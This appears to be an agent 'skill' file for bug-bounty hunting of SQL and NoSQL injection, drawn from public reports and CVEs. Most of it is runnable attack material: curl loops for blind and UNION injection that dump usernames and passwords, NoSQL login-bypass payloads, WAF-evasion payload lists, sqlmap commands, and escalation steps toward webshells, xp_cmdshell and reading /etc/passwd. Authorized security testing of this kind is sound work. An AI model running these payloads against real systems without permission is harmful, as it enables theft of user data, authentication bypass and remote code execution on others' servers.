---
name: hunt-sqli
description: Hunting skill for sqli vulnerabilities. Built from 12 public bug bounty reports including modern NoSQL injection (Rocket.Chat CVE-2021-22911 MongoDB $regex, Mongoose ORM CVE-2024-53900 $where bypass), modern ORM raw-fragment SQLi (Django CVE-2024-42005, Sequelize GHSA-wrh9-cjv3-2hpw), second-order SOQL injection (HackerOne Salesforce), time-based blind SQLi in GraphQL resolvers, and SQLi on OIDC-proxy backends. Use when hunting SQLi on any target. Dedicated NoSQL operator injection (MongoDB/CouchDB $where/$regex/$ne) is owned by hunt-nosqli — NoSQL appears here only as adjacent ORM/WAF context.
sources: github, hackerone_public, github_security_advisories, snyk_research, sonarsource_research
report_count: 29
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "/search?q=, /filter?category=, /sort?by=, /report?start_date="
  - "/api/v1/items?id=, /index.php?id=, ?page=&limit=&offset="
  - "X-Powered-By: PHP (likely MySQL/PostgreSQL)"
  - "X-Powered-By: Express (possible MongoDB/NoSQL)"
  - "DB error strings in responses (MySQL, PostgreSQL, MSSQL)"
  - "Content-Type: application/json with nested object params"
  - "WordPress /wp-content/plugins/ present"
  - "fetch(`/api/search?q=${userInput}`) patterns in JS bundles"
requires:
  - "endpoint with user-controlled input that may reach a backend query"
skip_if:
  - "target is entirely static (no backend query surface)"
  - "all inputs confirmed client-side-only (no server round-trip)"
related_skills:
  hunt-nosqli: "dedicated NoSQL operator injection ($where/$regex/$ne on MongoDB/CouchDB)"
  hunt-rce: "SQLi + FILE/xp_cmdshell/COPY FROM PROGRAM = RCE primitive"
  hunt-idor: "SQLi-extracted UUIDs feed IDOR enumeration at scale"
  hunt-auth-bypass: "' OR 1=1 -- in login = auth bypass via SQLi"
  security-arsenal: "WAF-bypass payload trees (union variants, time functions, NoSQLi operators)"
  triage-validation: "reproducibility gate — 200ms delta on sleep-10 is noise, not blind SQLi"

## CONTEXT

- SaaS multi-tenant DBs: one injection exposes all customer data
- Regional/legacy subdomains (.cn, .co, .io) often have weaker stacks
- Third-party plugins (WordPress, CMS) on enterprise domains = plugin supply chain risk
- Internal tools (Airflow, GitLab) promoted to external often have over-privileged DB connections
- "Authenticated-only" does not mean safe — internal tools have weak authz + superuser DB creds
- NoSQL devs believe "no SQL = no injection" and skip input validation entirely
- ORDER BY/GROUP BY clauses cannot use bound params — manual escaping is often wrong

## GRAPH

### 1. ENUMERATE_INPUTS
type: act
action: "Map all input vectors from Burp passive scan during normal app use"
run: |
  # Capture every parameter: GET, POST, JSON body, headers, cookies, path segments
  # Check response headers + error messages + Wappalyzer for tech stack
  # Note: User-Agent, Referer, X-Forwarded-For are also input vectors
note: "HTTP headers stored in DB without sanitization are a common overlooked vector"
→ 2. BASELINE_RESPONSE

### 2. BASELINE_RESPONSE
type: act
action: "Record normal response length, status code, and response time for a clean request"
run: |
  curl -s -o /tmp/sqli_baseline -w "status:%{http_code} size:%{size_download} time:%{time_total}\n" \
    "https://$TARGET/$ENDPOINT?$PARAM=clean_value" -H "Cookie: $SESSION_COOKIE"
note: "This baseline is your diff reference for all subsequent probes"
→ 3. ERROR_PROBE

### 3. ERROR_PROBE
type: probe
action: "Inject error-triggering characters and observe for DB errors or response changes"
run: |
  for P in "'" '"' '`' "'))" '""))'; do
    curl -s -o /tmp/sqli_err -w "[%{http_code} %{size_download}] $P\n" \
      "https://$TARGET/$ENDPOINT" --data-urlencode "$PARAM=${P}" -H "Cookie: $SESSION_COOKIE"
  done
  # Compare each response to baseline — look for:
  # - DB error messages (immediate confirmation)
  # - Response length change
  # - HTTP 500 errors
pass: "DB error message or significant response change" → 4. IDENTIFY_DB_TYPE
fail: "all responses identical to baseline" → 5. BOOLEAN_PROBE
note: "Distrust page-embedded hints ('use blind'). Decide technique from LIVE responses only"

### 4. IDENTIFY_DB_TYPE
type: decide
action: "Determine database type from error messages or tech stack signals"
conditions:
  - "MySQL error strings (You have an error in your SQL syntax, mysql_)" → 6. DETERMINE_TECHNIQUE
  - "PostgreSQL error strings (ERROR: syntax error at, pg_)" → 6. DETERMINE_TECHNIQUE
  - "MSSQL error strings (Unclosed quotation mark, mssql_)" → 6. DETERMINE_TECHNIQUE
  - "SQLite error strings (SQLITE_ERROR, near \")" → 6. DETERMINE_TECHNIQUE
  - "MongoDB/NoSQL indicators (JSON body, $operator patterns)" → 12. NOSQL_PROBE
  - "No clear DB type" → 6. DETERMINE_TECHNIQUE
note: "DB type determines payload syntax for time/union/blind attacks"

### 5. BOOLEAN_PROBE
type: probe
action: "Send true/false boolean conditions and compare response differential"
run: |
  # True condition
  curl -s -o /tmp/sqli_true -w "%{size_download}\n" \
    "https://$TARGET/$ENDPOINT" --data-urlencode "$PARAM=1 AND 1=1" -H "Cookie: $SESSION_COOKIE"
  # False condition
  curl -s -o /tmp/sqli_false -w "%{size_download}\n" \
    "https://$TARGET/$ENDPOINT" --data-urlencode "$PARAM=1 AND 1=2" -H "Cookie: $SESSION_COOKIE"
  diff /tmp/sqli_true /tmp/sqli_false
pass: "true/false responses differ (length, content, or status)" → 6. DETERMINE_TECHNIQUE
fail: "no differential" → 7. TIME_PROBE

### 6. DETERMINE_TECHNIQUE
type: decide
action: "Pick technique by whether the endpoint REFLECTS query results"
conditions:
  - "endpoint shows rows/data back to user (search, listing, report page)" → 8. UNION_COLUMN_COUNT
  - "boolean differential confirmed but no reflected data" → 10. BLIND_BOOLEAN_EXTRACT
  - "no reflection, no boolean diff, but error-based confirmed" → 7. TIME_PROBE
note: "ALWAYS prefer the fastest technique. UNION is a few requests. Blind boolean is hundreds. Time-based is last resort"

### 7. TIME_PROBE
type: probe
action: "Test time-based blind injection with DB-specific sleep functions"
run: |
  # Baseline timing (3 runs)
  for i in 1 2 3; do
    curl -s -o /dev/null -w "%{time_total}\n" "https://$TARGET/$ENDPOINT?$PARAM=clean" -H "Cookie: $SESSION_COOKIE"
  done > /tmp/sqli_time_baseline
  # Inject sleep (try each DB type)
  # MySQL:
  curl -s -o /dev/null -w "%{time_total}\n" \
    "https://$TARGET/$ENDPOINT" --data-urlencode "$PARAM=1 AND SLEEP(5)--" -H "Cookie: $SESSION_COOKIE"
  # PostgreSQL:
  curl -s -o /dev/null -w "%{time_total}\n" \
    "https://$TARGET/$ENDPOINT" --data-urlencode "$PARAM=1; SELECT pg_sleep(5)--" -H "Cookie: $SESSION_COOKIE"
  # MSSQL:
  curl -s -o /dev/null -w "%{time_total}\n" \
    "https://$TARGET/$ENDPOINT" --data-urlencode "$PARAM=1; WAITFOR DELAY '0:0:5'--" -H "Cookie: $SESSION_COOKIE"
pass: "response time delta > 4s above baseline average" → 10. BLIND_BOOLEAN_EXTRACT
fail: "no significant timing difference" → 11. WAF_BYPASS
note: "Require statistical evidence: 5 trials at 0s vs 5 trials at 5s, non-overlapping intervals. 200ms delta on sleep-10 is NOISE"

### 8. UNION_COLUMN_COUNT
type: probe
action: "Enumerate column count exhaustively — this is everything for UNION. Never guess."
run: |
  # Method 1: ORDER BY increment until error
  for i in $(seq 1 15); do
    CODE=$(curl -s -o /dev/null -w "%{http_code}" \
      "https://$TARGET/$ENDPOINT" --data-urlencode "$PARAM=' ORDER BY $i-- -" -H "Cookie: $SESSION_COOKIE")
    echo "ORDER BY $i → $CODE"
  done
  # column_count = last i before error
  # Method 2: UNION SELECT NULLs (try up to 12)
  for i in $(seq 1 12); do
    NULLS=$(printf 'NULL%.0s,' $(seq 1 $i) | sed 's/,$//')
    CODE=$(curl -s -o /dev/null -w "%{http_code} %{size_download}" \
      "https://$TARGET/$ENDPOINT" --data-urlencode "$PARAM=' UNION SELECT $NULLS-- -" -H "Cookie: $SESSION_COOKIE")
    echo "UNION $i cols → $CODE"
  done
  # Correct count = when UNION stops erroring / starts returning extra rows
pass: "found column count (ORDER BY errors at N+1, or UNION succeeds at N)" → 9. UNION_EXTRACT
fail: "all attempts error (WAF blocking or not injectable)" → 11. WAF_BYPASS
note: "A UNION with wrong column count silently returns no rows — looks identical to 'not vulnerable'. Do NOT stop at 3-4; tables often have 5+ columns. Most failed SQLi attempts are just a wrong column count"

### 9. UNION_EXTRACT
type: extract
action: "Find reflected columns, then dump data through them"
run: |
  # Step 1: Find which columns are reflected — replace NULLs with markers
  COLS="1,2,3,4,5"  # use actual count from step 8
  curl -s "https://$TARGET/$ENDPOINT" \
    --data-urlencode "$PARAM=' UNION SELECT $COLS-- -" -H "Cookie: $SESSION_COOKIE" | grep -oE '[1-5]'
  # Step 2: Enumerate schema (MySQL example)
  curl -s "https://$TARGET/$ENDPOINT" \
    --data-urlencode "$PARAM=' UNION SELECT 1,group_concat(table_name),3,4,5 FROM information_schema.tables WHERE table_schema=database()-- -" \
    -H "Cookie: $SESSION_COOKIE"
  # Step 3: Dump target table
  curl -s "https://$TARGET/$ENDPOINT" \
    --data-urlencode "$PARAM=' UNION SELECT 1,username,password,4,5 FROM users-- -" \
    -H "Cookie: $SESSION_COOKIE"
evidence: "extracted data (password hashes, emails, table contents) visible in response body"
→ 15. WRITE_FINDING

### 10. BLIND_BOOLEAN_EXTRACT
type: extract
action: "Extract data character-by-character via boolean or time differential"
run: |
  # Boolean extraction (if boolean diff confirmed)
  for POS in $(seq 1 50); do
    for CHAR in {a..z} {0..9}; do
      RESP=$(curl -s -o /dev/null -w "%{size_download}" \
        "https://$TARGET/$ENDPOINT" \
        --data-urlencode "$PARAM=1 AND SUBSTR((SELECT database()),${POS},1)='${CHAR}'-- -" \
        -H "Cookie: $SESSION_COOKIE")
      # Compare to true-condition baseline size
    done
  done
  # Time-based extraction (if only timing works)
  # AND IF(SUBSTR((SELECT database()),1,1)='a', SLEEP(3), 0)-- -
note: "Blind = last resort. Costs hundreds of requests. Use sqlmap for automation once injection point is confirmed"
→ 13. SQLMAP_CONFIRM

### 11. WAF_BYPASS
type: probe
action: "Try WAF evasion techniques when standard payloads are blocked"
run: |
  # See PAYLOADS section: waf_bypass_* sets
  # Space substitution: SELECT/**/username/**/FROM/**/users
  # Case variation: SeLeCt UsErNaMe FrOm UsErS
  # URL encoding: %27 = ', %2527 = double-encode
  # MySQL version comments: /*!50000SELECT*/ username FROM users
  # Function substitution: BENCHMARK(10000000,MD5(1)) when SLEEP blocked
  # Header injection (bypasses URL-only WAFs):
  curl -H "X-Forwarded-For: 127.0.0.1' AND SLEEP(5)--" "https://$TARGET/"
  curl -H "User-Agent: test' AND SLEEP(5)--" "https://$TARGET/"
  # Chunked transfer encoding to bypass body inspection
pass: "any bypass payload gets through (error/boolean/time response)" → 6. DETERMINE_TECHNIQUE
fail: "all bypass attempts blocked" → 14. NOT_VULNERABLE

### 12. NOSQL_PROBE
type: probe
action: "Test MongoDB/NoSQL object injection via JSON body and PHP-style array params"
run: |
  # JSON body injection
  curl -s -X POST "https://$TARGET/$ENDPOINT" \
    -H "Content-Type: application/json" \
    -d '{"username": {"$gt": ""}, "password": {"$gt": ""}}'
  # Query string injection
  curl -s "https://$TARGET/$ENDPOINT?username[\$ne]=invalid&password[\$ne]=invalid"
  # $regex for data extraction
  curl -s -X POST "https://$TARGET/$ENDPOINT" \
    -H "Content-Type: application/json" \
    -d '{"username": {"$regex": "^admin"}, "password": {"$regex": ".*"}}'
  # $where for blind extraction (Mongoose pattern)
  curl -s -X POST "https://$TARGET/$ENDPOINT" \
    -H "Content-Type: application/json" \
    -d '{"username": {"$where": "sleep(5000) || true"}}'
pass: "auth bypass (200 with user data) or timing differential or different error" → 15. WRITE_FINDING
fail: "all responses identical to baseline" → 11. WAF_BYPASS
note: "NoSQL devs assume 'no SQL = no injection'. Also try Unicode escapes in JSON keys to bypass WAFs: {\"$\\u0067t\": \"\"}"

### 13. SQLMAP_CONFIRM
type: probe
action: "Automate confirmation and extraction with sqlmap on confirmed injection points"
run: |
  # Basic scan
  sqlmap -u "https://$TARGET/$ENDPOINT?$PARAM=test" --dbs --level=3 --risk=2 --batch
  # With POST data
  sqlmap -u "https://$TARGET/$ENDPOINT" --data="$PARAM=test" --dbs --batch
  # With cookie auth
  sqlmap -u "https://$TARGET/$ENDPOINT" --cookie="$SESSION_COOKIE" --dbs --batch --level=5
  # With tamper scripts for WAF bypass
  sqlmap -u "https://$TARGET/$ENDPOINT?$PARAM=test" --tamper=space2comment,between --dbs --batch
pass: "sqlmap confirms injection and enumerates databases" → 15. WRITE_FINDING
fail: "sqlmap finds nothing" → 14. NOT_VULNERABLE

### 14. NOT_VULNERABLE
type: report
severity: none
action: "No SQLi confirmed on this endpoint. Record in brain and move to next target."

### 15. WRITE_FINDING
type: report
severity: Critical
title: "SQL Injection — {type} on {endpoint}"
evidence:
  - "extracted data visible in response (UNION) OR timing proof with statistical confidence (blind) OR auth bypass demonstrated (boolean)"
  - "sqlmap --dbs output showing database enumeration"
  - "single curl command that reproduces the issue"
  - "for NoSQL: bypassed authentication or extracted collection data"
capture: |
  scripts/capture.sh <id> <method> <url>
escalate:
  - "UNION-based extraction of information_schema → map all tables"
  - "File read/write: LOAD_FILE('/etc/passwd'), INTO OUTFILE for webshell (hunt-rce)"
  - "Stacked queries: MSSQL xp_cmdshell, Postgres COPY FROM PROGRAM (hunt-rce)"
  - "Extract user UUIDs → feed into hunt-idor for mass enumeration"

## PAYLOADS

### error_probes
context: "Initial error-based injection detection"
values: |
  '
  ''
  `
  ')
  "))
  ' OR '1'='1
  ' OR 1=1--
  " OR 1=1--
  ' OR 1=1#
  admin'--

### boolean_blind
context: "Boolean-based blind detection and extraction"
values: |
  ' AND 1=1--  (true)
  ' AND 1=2--  (false)
  ' AND SUBSTRING(version(),1,1)='5'--
  1 AND (SELECT COUNT(*) FROM users) > 0--

### time_blind
context: "Time-based blind detection per DB type"
values: |
  MySQL:      ' AND SLEEP(5)--
  MySQL:      1; SELECT SLEEP(5)--
  PostgreSQL: '; SELECT pg_sleep(5)--
  PostgreSQL: 1 AND (SELECT 1 FROM pg_sleep(5))--
  MSSQL:      '; WAITFOR DELAY '0:0:5'--
  SQLite:     ' AND (SELECT LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(300000000/2)))))==1--

### union_enum
context: "UNION-based column enumeration and extraction"
values: |
  ' ORDER BY 1--
  ' ORDER BY 2--  (increment until error → count = last good)
  ' UNION SELECT NULL--
  ' UNION SELECT NULL,NULL--  (keep adding NULLs up to ~12)
  ' UNION SELECT 1,database(),3--
  ' UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables WHERE table_schema=database()--

### nosql_operators
context: "MongoDB/NoSQL operator injection"
values: |
  {"username": {"$gt": ""}, "password": {"$gt": ""}}
  {"username": {"$regex": ".*"}, "password": {"$regex": ".*"}}
  {"$where": "this.username == this.password"}
  username[$ne]=invalid&password[$ne]=invalid
  username[$regex]=.*&password[$regex]=.*

### waf_bypass_space
context: "Space character substitution to bypass keyword WAFs"
values: |
  SELECT/**/username/**/FROM/**/users
  SEL/**/ECT username FROM users
  %09SELECT%09username%09FROM%09users  (tab)
  SELECT%0Ausername%0AFROM%0Ausers    (newline)

### waf_bypass_case
context: "Case variation and comment injection"
values: |
  SeLeCt UsErNaMe FrOm UsErS
  SE/**/LECT username FR/**/OM users
  /*!SELECT*/ username /*!FROM*/ users
  /*!50000SELECT*/ username FROM users

### waf_bypass_encoding
context: "URL/double/unicode encoding"
values: |
  %27 = '   %20 = space   %23 = #
  %2527 = double-encoded '
  Unicode: ʼ (U+02BC) as quote substitute
  HTML entity: &#39; (in reflected contexts)

### waf_bypass_operators
context: "Operator and function substitution"
values: |
  ' || '1'='1       (instead of OR)
  ' && '1'='1       (instead of AND)
  UNION ALL SELECT  (instead of UNION SELECT)
  BENCHMARK(10000000,MD5(1))  (instead of SLEEP)
  GET_LOCK('a',5)             (instead of SLEEP)

### source_grep
context: "Patterns to find unsanitized query construction in JS source"
values: |
  grep -r "query\s*+=" src/
  grep -r "WHERE.*\+" src/
  grep -r "\.find({" src/ | grep -v "sanitize\|escape"
  grep -rE "db\.query\(.*\+" src/

## VALIDATION

Before reporting, answer ALL three:

1. **What can the attacker DO right now?** Must demonstrate at least one of:
   - Extract database version/name via error or UNION
   - Prove time-delay control (5s sleep, confirmed by statistical timing)
   - Extract a row from information_schema.tables
   - Bypass authentication via boolean injection
   - For NoSQL: bypass login or extract collection data
   Note: error message change alone with no data extraction or timing proof = Informational only

2. **What does the victim LOSE?** Must identify specific data at risk:
   - PII (names, emails, passwords, addresses)
   - Auth credentials or session tokens
   - Business data (transactions, proprietary records)
   Note: generic "database could be read" without naming the table/data weakens the report

3. **Can it be reproduced in 10 minutes from scratch?** Must have:
   - Single curl command or Burp request that demonstrates the vuln
   - No dependency on expiring session state
   - SQLMap tamper script or manual payload that consistently triggers
   - Screen recording or step-by-step a triage engineer can follow alone

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| SQLi with FILE/xp_cmdshell/COPY FROM PROGRAM | hunt-rce | MSSQL: `EXEC xp_cmdshell 'whoami'` → RCE as SYSTEM. Postgres: `COPY ... FROM PROGRAM 'id'`. MySQL: `INTO OUTFILE` webshell to web-root |
| SQLi extracts users.uuid column | hunt-idor | Feed UUIDs into `/api/users/{uuid}/profile` → confirmed mass IDOR with PII |
| SQLi on password_reset_tokens table | hunt-auth-bypass | Read/insert token for admin → ATO without original password |
| SQLi on login form (' OR 1=1 --) | hunt-auth-bypass | Direct authentication bypass |

## REFERENCES

- Rocket.Chat CVE-2021-22911: pre-auth blind NoSQL via MongoDB $regex on getPasswordPolicy → brute-force reset token → admin RCE (H1 #1130721)
- Mongoose CVE-2024-53900: $where injection via populate({match}) — ORM assumed safe, wasn't (GHSA-m7xq-9374-9rvx)
- Django CVE-2024-42005: QuerySet.values() JSONField column-alias injection — CVSS 9.8, unquoted aliases from user JSON keys (H1 #2646493)
- Mozilla H1 #2209130: boolean blind SQLi on /invite endpoint — raw SQL for "short opaque" code lookup
- Uber sctrack: regional PHP subdomain, uid param concatenated into MySQL, time-based blind → full DB (legacy stack pattern)
- Uber WordPress: Huge IT Video Gallery plugin album_id unparameterized on enterprise domain (plugin supply chain)
- Airflow: authenticated filter/search SQLi, DB superuser creds → full read/write + potential OS command exec
- Sequelize GHSA-wrh9-cjv3-2hpw: ORM raw-fragment SQLi bypass
